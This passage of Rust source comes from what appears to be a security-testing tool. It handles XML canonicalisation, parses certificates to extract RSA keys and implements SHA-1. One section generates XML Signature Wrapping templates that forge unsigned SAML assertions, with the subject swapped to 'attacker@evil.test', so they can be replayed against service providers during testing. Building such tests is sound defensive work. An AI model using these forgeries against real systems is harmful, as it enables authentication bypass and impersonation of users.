            buf.extend_from_slice(b"=\"");
            escape_attr(uri, buf);
            buf.push(b'"');
        }
        upsert(&mut child_ctx, p.clone(), uri.clone());
    }

    // --- attributes, sorted by (namespace uri, local name) ---
    let mut attrs: Vec<roxmltree::Attribute> = el.attributes().collect();
    attrs.sort_by(|a, b| {
        let ka = (a.namespace().unwrap_or(""), a.name());
        let kb = (b.namespace().unwrap_or(""), b.name());
        ka.cmp(&kb)
    });
    for a in attrs {
        let aqname = match a.namespace() {
            Some(uri) => {
                let p = el.lookup_prefix(uri).unwrap_or("");
                if p.is_empty() {
                    a.name().to_string()
                } else {
                    format!("{p}:{}", a.name())
                }
            }
            None => a.name().to_string(),
        };
        buf.push(b' ');
        buf.extend_from_slice(aqname.as_bytes());
        buf.extend_from_slice(b"=\"");
        escape_attr(a.value(), buf);
        buf.push(b'"');
    }
    buf.push(b'>');

    // --- children ---
    for child in el.children() {
        if Some(child.id()) == excluded {
            continue;
        }
        if child.is_element() && child.ancestors().any(|an| Some(an.id()) == excluded) {
            continue;
        }
        match child.node_type() {
            roxmltree::NodeType::Element => {
                write_element(
                    &child,
                    &child_ctx,
                    excluded,
                    with_comments,
                    inclusive_prefixes,
                    buf,
                );
            }
            roxmltree::NodeType::Text => {
                if let Some(t) = child.text() {
                    escape_text(t, buf);
                }
            }
            roxmltree::NodeType::Comment => {
                if with_comments {
                    buf.extend_from_slice(b"<!--");
                    if let Some(t) = child.text() {
                        buf.extend_from_slice(t.as_bytes());
                    }
                    buf.extend_from_slice(b"-->");
                }
            }
            roxmltree::NodeType::PI => {
                if let Some(pi) = child.pi() {
                    buf.extend_from_slice(b"<?");
                    buf.extend_from_slice(pi.target.as_bytes());
                    if let Some(v) = pi.value {
                        buf.push(b' ');
                        buf.extend_from_slice(v.as_bytes());
                    }
                    buf.extend_from_slice(b"?>");
                }
            }
            roxmltree::NodeType::Root => {}
        }
    }

    buf.extend_from_slice(b"</");
    buf.extend_from_slice(el_qname.as_bytes());
    buf.push(b'>');
}

fn upsert(ctx: &mut Vec<(String, String)>, prefix: String, uri: String) {
    if let Some(slot) = ctx.iter_mut().find(|(p, _)| *p == prefix) {
        slot.1 = uri;
    } else {
        ctx.push((prefix, uri));
    }
}

/// The literal prefix the element uses (empty = default namespace).
fn prefix_of(el: &roxmltree::Node) -> String {
    match el.tag_name().namespace() {
        Some(uri) => el.lookup_prefix(uri).unwrap_or("").to_string(),
        None => String::new(),
    }
}

fn qname(el: &roxmltree::Node, prefix: &str) -> String {
    if prefix.is_empty() {
        el.tag_name().name().to_string()
    } else {
        format!("{prefix}:{}", el.tag_name().name())
    }
}

fn escape_text(s: &str, buf: &mut Vec<u8>) {
    for &b in s.as_bytes() {
        match b {
            b'&' => buf.extend_from_slice(b"&amp;"),
            b'<' => buf.extend_from_slice(b"&lt;"),
            b'>' => buf.extend_from_slice(b"&gt;"),
            b'\r' => buf.extend_from_slice(b"&#xD;"),
            _ => buf.push(b),
        }
    }
}

fn escape_attr(s: &str, buf: &mut Vec<u8>) {
    for &b in s.as_bytes() {
        match b {
            b'&' => buf.extend_from_slice(b"&amp;"),
            b'<' => buf.extend_from_slice(b"&lt;"),
            b'"' => buf.extend_from_slice(b"&quot;"),
            b'\t' => buf.extend_from_slice(b"&#x9;"),
            b'\n' => buf.extend_from_slice(b"&#xA;"),
            b'\r' => buf.extend_from_slice(b"&#xD;"),
            _ => buf.push(b),
        }
    }
}

fn inclusive_prefix_list(reference: &roxmltree::Node) -> Vec<String> {
    // The InclusiveNamespaces element lives inside the exc-c14n Transform.
    for t in child(reference, "Transforms")
        .into_iter()
        .flat_map(|t| t.children())
        .filter(|n| is_dsig(n, "Transform"))
    {
        if let Some(uri) = t.attribute("Algorithm")
            && (uri == ALG_EXC_C14N || uri == ALG_EXC_C14N_COMMENTS)
        {
            return inclusive_prefix_list_of(&t);
        }
    }
    Vec::new()
}

fn inclusive_prefix_list_of(parent: &roxmltree::Node) -> Vec<String> {
    parent
        .descendants()
        .find(|n| n.is_element() && n.tag_name().name() == "InclusiveNamespaces")
        .and_then(|n| n.attribute("PrefixList"))
        .map(|v| v.split_whitespace().map(str::to_string).collect())
        .unwrap_or_default()
}

fn is_known_transform(t: &str) -> bool {
    matches!(t, ALG_ENVELOPED | ALG_EXC_C14N | ALG_EXC_C14N_COMMENTS)
}

// ---------------------------------------------------------------------------
// X509 → RSA public key (minimal DER walk, no new dependency)
// ---------------------------------------------------------------------------

/// Read an RSA public key from a DER-encoded X.509 certificate by walking to
/// its `subjectPublicKeyInfo` and handing those bytes to the SPKI decoder.
pub fn rsa_public_from_cert_der(der: &[u8]) -> Result<PublicKey, AuthError> {
    let spki = spki_from_cert(der)?;
    PublicKey::from_public_key_der(&spki).map_err(|e| AuthError::Key(e.to_string()))
}

/// Read an RSA public key from a PEM certificate.
pub fn rsa_public_from_cert_pem(pem: &str) -> Result<PublicKey, AuthError> {
    let der = pem_body(pem, "CERTIFICATE")
        .ok_or_else(|| AuthError::Key("no CERTIFICATE block in PEM".into()))?;
    rsa_public_from_cert_der(&der)
}

fn pem_body(pem: &str, label: &str) -> Option<Vec<u8>> {
    let begin = format!("-----BEGIN {label}-----");
    let end = format!("-----END {label}-----");
    let start = pem.find(&begin)? + begin.len();
    let stop = pem[start..].find(&end)? + start;
    let b64: String = pem[start..stop].split_whitespace().collect();
    B64.decode(b64.as_bytes()).ok()
}

/// Walk `Certificate ::= SEQ { tbs, sigAlg, sigValue }`, into
/// `tbsCertificate ::= SEQ { [0] version?, serial, sigAlg, issuer, validity,
/// subject, subjectPublicKeyInfo, ... }` and return the SPKI SEQUENCE bytes.
fn spki_from_cert(der: &[u8]) -> Result<Vec<u8>, AuthError> {
    let (tag, cert_body, _) = der_read(der, 0)?;
    if tag != 0x30 {
        return Err(AuthError::Key("certificate is not a SEQUENCE".into()));
    }
    let (ttag, tbs_body, _) = der_read(der, cert_body.0)?;
    if ttag != 0x30 {
        return Err(AuthError::Key("tbsCertificate is not a SEQUENCE".into()));
    }
    // Iterate tbs children: optionally [0] version, then 6 fields to SPKI.
    let mut pos = tbs_body.0;
    let tbs_end = tbs_body.1;
    let (first_tag, _, first_next) = der_peek(der, pos, tbs_end)?;
    // Skip explicit [0] version if present (context class, constructed: 0xA0).
    if first_tag == 0xA0 {
        pos = first_next;
    }
    // Now: serial, signature, issuer, validity, subject, SPKI.
    for _ in 0..5 {
        let (_, _, next) = der_peek(der, pos, tbs_end)?;
        pos = next;
    }
    let (spki_tag, _spki_body, spki_next) = der_peek(der, pos, tbs_end)?;
    if spki_tag != 0x30 {
        return Err(AuthError::Key(
            "subjectPublicKeyInfo is not a SEQUENCE".into(),
        ));
    }
    Ok(der[pos..spki_next].to_vec())
}

/// Read one DER TLV at `at`. Returns (tag, (value_start, value_end), next).
fn der_read(der: &[u8], at: usize) -> Result<(u8, (usize, usize), usize), AuthError> {
    der_peek(der, at, der.len())
}

/// Like `der_read` but bounded by `limit`.
fn der_peek(der: &[u8], at: usize, limit: usize) -> Result<(u8, (usize, usize), usize), AuthError> {
    let bad = || AuthError::Key("malformed DER in certificate".into());
    if at >= limit {
        return Err(bad());
    }
    let tag = der[at];
    let mut i = at + 1;
    if i >= limit {
        return Err(bad());
    }
    let first = der[i];
    i += 1;
    let len = if first & 0x80 == 0 {
        first as usize
    } else {
        let n = (first & 0x7f) as usize;
        if n == 0 || n > 4 || i + n > limit {
            return Err(bad());
        }
        let mut l = 0usize;
        for _ in 0..n {
            l = (l << 8) | der[i] as usize;
            i += 1;
        }
        l
    };
    let value_start = i;
    let value_end = value_start.checked_add(len).ok_or_else(bad)?;
    if value_end > limit {
        return Err(bad());
    }
    Ok((tag, (value_start, value_end), value_end))
}

// ---------------------------------------------------------------------------
// XML Signature Wrapping (XSW) templates
// ---------------------------------------------------------------------------

/// One signature-wrapping attack variant to replay against an SP.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct XswTemplate {
    /// Short name, e.g. `xsw-sibling-assertion`.
    pub name: String,
    pub description: String,
    /// The mutated XML.
    pub xml: String,
}

/// Build signature-wrapping templates from a signed SAML document. Each one
/// keeps the original signed element byte-for-byte (so its signature still
/// verifies in isolation) and adds or moves a forged element the SP might
/// consume instead. These are for an analyst to replay against a service
/// provider that is in scope; whether any is accepted is the finding.
pub fn xsw_templates(xml: &str) -> Result<Vec<XswTemplate>, AuthError> {
    let doc = roxmltree::Document::parse(xml).map_err(|e| AuthError::Input(format!("xml: {e}")))?;

    // Find the signed assertion: an Assertion with a child Signature.
    let assertion = doc.descendants().find(|n| {
        n.is_element()
            && n.tag_name().namespace() == Some(NS_ASSERTION)
            && n.tag_name().name() == "Assertion"
            && n.children().any(|c| is_dsig(&c, "Signature"))
    });
    let assertion = match assertion {
        Some(a) => a,
        None => return Ok(Vec::new()),
    };
    let a_range = assertion.range();
    let signed = &xml[a_range.clone()];
    let orig_id = assertion.attribute("ID").unwrap_or("signed").to_string();
    let forged_id = format!("{orig_id}_evil");

    // The embedded signature's range, relative to the assertion fragment. The
    // fragment cannot be re-parsed on its own (its namespace prefixes are
    // declared on an ancestor), so we take the range from the full-document
    // parse where those prefixes are in scope.
    let sig_rel_range = assertion
        .children()
        .find(|c| is_dsig(c, "Signature"))
        .map(|s| {
            let r = s.range();
            (r.start - a_range.start)..(r.end - a_range.start)
        });

    // A forged copy with a changed ID and a swapped NameID, unsigned.
    let forged = forge_assertion(signed, &orig_id, &forged_id, sig_rel_range);

    let mut out = Vec::new();

    // XSW: a forged assertion as a preceding sibling of the signed one. Many
    // SPs read the first assertion but verify the signed one.
    out.push(XswTemplate {
        name: "xsw-preceding-sibling".into(),
        description: "Forged unsigned assertion inserted before the original signed assertion. Tests SPs that process the first assertion but validate the signed one.".into(),
        xml: splice(xml, a_range.start, a_range.start, &forged),
    });

    // XSW: forged assertion as a following sibling.
    out.push(XswTemplate {
        name: "xsw-following-sibling".into(),
        description: "Forged unsigned assertion inserted after the original signed assertion."
            .into(),
        xml: splice(xml, a_range.end, a_range.end, &forged),
    });

    // XSW: wrap the original signed assertion inside the forged one, so the
    // signature still resolves its reference by ID but the SP sees the forged
    // outer assertion's data.
    let wrapped = wrap_signed_inside_forged(signed, &orig_id, &forged_id);
    out.push(XswTemplate {
        name: "xsw-wrapped-signed".into(),
        description: "Forged assertion that embeds the original signed assertion (kept intact so its signature still verifies by ID). Tests reference resolution that finds the signed element anywhere in the tree.".into(),
        xml: splice(xml, a_range.start, a_range.end, &wrapped),
    });

    Ok(out)
}

/// Copy a signed assertion into a forged, *unsigned* decoy: strip the embedded
/// signature, change the top-level ID and the subject NameID. The decoy is
/// what an XSW attack wants the SP to consume; it carries no signature of its
/// own, so the only signature left in the document is the original (which
/// still verifies). Whether the SP accepts the decoy is the finding.
fn forge_assertion(
    signed: &str,
    orig_id: &str,
    forged_id: &str,
    sig_rel_range: Option<std::ops::Range<usize>>,
) -> String {
    let stripped = match sig_rel_range {
        Some(r) => format!("{}{}", &signed[..r.start], &signed[r.end..]),
        None => signed.to_string(),
    };
    let s = stripped.replacen(
        &format!("ID=\"{orig_id}\""),
        &format!("ID=\"{forged_id}\""),
        1,
    );
    swap_nameid(&s)
}

/// Build `<forged><original signed assertion/></forged>`: the forged assertion
/// carries the attacker's data while physically containing the untouched
/// signed assertion so an ID-based reference still resolves to valid bytes.
fn wrap_signed_inside_forged(signed: &str, orig_id: &str, forged_id: &str) -> String {
    // Outer forged assertion: a shallow copy of the signed one's start tag with
    // a new ID, the attacker's NameID, then the whole original as a child.
    let open_end = match signed.find('>') {
        Some(i) => i + 1,
        None => return signed.to_string(),
    };
    let start_tag = signed[..open_end].replacen(
        &format!("ID=\"{orig_id}\""),
        &format!("ID=\"{forged_id}\""),
        1,
    );
    // Close the forged outer element with the same (possibly prefixed) name.
    let close = outer_close_tag(signed);
    format!("{start_tag}{signed}{close}")
}

fn outer_close_tag(signed: &str) -> String {
    // The element name is the token after '<' up to whitespace, '/', or '>'.
    let name: String = signed
        .strip_prefix('<')
        .unwrap_or(signed)
        .chars()
        .take_while(|c| !c.is_whitespace() && *c != '>' && *c != '/')
        .collect();
    format!("</{name}>")
}

fn swap_nameid(s: &str) -> String {
    // Replace the text of the first NameID with an attacker value, leaving the
    // tags in place. Best-effort string edit; the forged assertion is a decoy.
    if let Some(open) = s.find("NameID")
        && let Some(gt) = s[open..].find('>').map(|i| open + i + 1)
        && let Some(lt) = s[gt..].find('<').map(|i| gt + i)
    {
        let mut out = String::with_capacity(s.len() + 8);
        out.push_str(&s[..gt]);
        out.push_str("attacker@evil.test");
        out.push_str(&s[lt..]);
        out
    } else {
        s.to_string()
    }
}

fn splice(src: &str, start: usize, end: usize, insert: &str) -> String {
    let mut out = String::with_capacity(src.len() + insert.len());
    out.push_str(&src[..start]);
    out.push_str(insert);
    out.push_str(&src[end..]);
    out
}

// ---------------------------------------------------------------------------
// small helpers
// ---------------------------------------------------------------------------

fn is_dsig(n: &roxmltree::Node, local: &str) -> bool {
    n.is_element() && n.tag_name().namespace() == Some(NS_DSIG) && n.tag_name().name() == local
}

fn child<'a, 'input>(
    n: &roxmltree::Node<'a, 'input>,
    local: &str,
) -> Option<roxmltree::Node<'a, 'input>> {
    n.children().find(|c| is_dsig(c, local))
}

fn element_by_id<'a, 'input>(
    doc: &'a roxmltree::Document<'input>,
    id: &str,
) -> Option<roxmltree::Node<'a, 'input>> {
    doc.descendants()
        .find(|n| n.is_element() && n.attribute("ID") == Some(id))
}

fn ct_eq_str(a: &str, b: &str) -> bool {
    let (a, b) = (a.as_bytes(), b.as_bytes());
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b) {
        diff |= x ^ y;
    }
    diff == 0
}

/// SHA-1 of `data` as raw bytes (adapted from `crates/scan/src/zap/util.rs`;
/// XML-DSig still allows SHA-1 digests and RSA-SHA1 signatures, so a verifier
/// must be able to compute it to report on them).
fn sha1(data: &[u8]) -> [u8; 20] {
    let mut h: [u32; 5] = [0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476, 0xC3D2E1F0];
    let bit_len = (data.len() as u64).wrapping_mul(8);
    let mut msg = data.to_vec();
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bit_len.to_be_bytes());
    for block in msg.chunks_exact(64) {
        let mut w = [0u32; 80];
        for (i, word) in block.chunks_exact(4).enumerate() {
            w[i] = u32::from_be_bytes([word[0], word[1], word[2], word[3]]);
        }
        for i in 16..80 {
            w[i] = (w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16]).rotate_left(1);
        }
        let [mut a, mut b, mut c, mut d, mut e] = h;
        for (i, wi) in w.iter().enumerate() {
            let (f, k) = match i {
                0..=19 => ((b & c) | (!b & d), 0x5A827999),
                20..=39 => (b ^ c ^ d, 0x6ED9EBA1),
                40..=59 => ((b & c) | (b & d) | (c & d), 0x8F1BBCDC),
                _ => (b ^ c ^ d, 0xCA62C1D6),
            };
            let t = a
                .rotate_left(5)
                .wrapping_add(f)
                .wrapping_add(e)
                .wrapping_add(k)
                .wrapping_add(*wi);
            e = d;
            d = c;
            c = b.rotate_left(30);
            b = a;
            a = t;
        }
        for (x, v) in h.iter_mut().zip([a, b, c, d, e]) {
            *x = x.wrapping_add(v);
        }
    }
    let mut out = [0u8; 20];
    for (i, word) in h.iter().enumerate() {
        out[i * 4..i * 4 + 4].copy_from_slice(&word.to_be_bytes());
    }
    out
}

#[cfg(test)]
mod tests;
